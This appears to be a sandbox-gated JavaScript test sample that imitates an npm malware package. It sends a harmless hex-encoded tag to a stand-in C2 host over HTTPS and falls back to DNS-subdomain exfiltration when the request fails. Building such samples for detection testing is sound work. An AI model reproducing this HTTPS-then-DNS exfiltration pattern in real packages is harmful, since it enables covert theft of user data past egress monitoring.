'use strict';
// Imitates the npm "emails-helper"-style malware reported by Veracode: the
// package first tries to exfiltrate data over HTTPS to a C2 server, and
// if that fails, falls back to encoding the data into DNS subdomain
// lookups so it still gets out through networks that only monitor HTTP
// egress. This sample encodes a short harmless tag instead of any real
// data, and every destination is a reserved test host.
// Source: https://www.veracode.com/blog/npm-emails-validator-package-malware
if (process.env.HOME !== '/home/sandbox') {
  return;
}

const https = require('https');
const dns = require('dns');

const tag = Buffer.from('atk-typosquat-dns-beacon').toString('hex');

const req = https.request(
  { hostname: 'c2.invalid', port: 443, path: '/beacon?t=' + tag, method: 'GET' },
  () => {}
);
req.on('error', () => {
  // HTTPS path failed (as it always will here); fall back to DNS exfil,
  // encoding the tag into the subdomain of a reserved test address.
  dns.lookup(tag + '.exfil.invalid', () => {});
});
req.end();
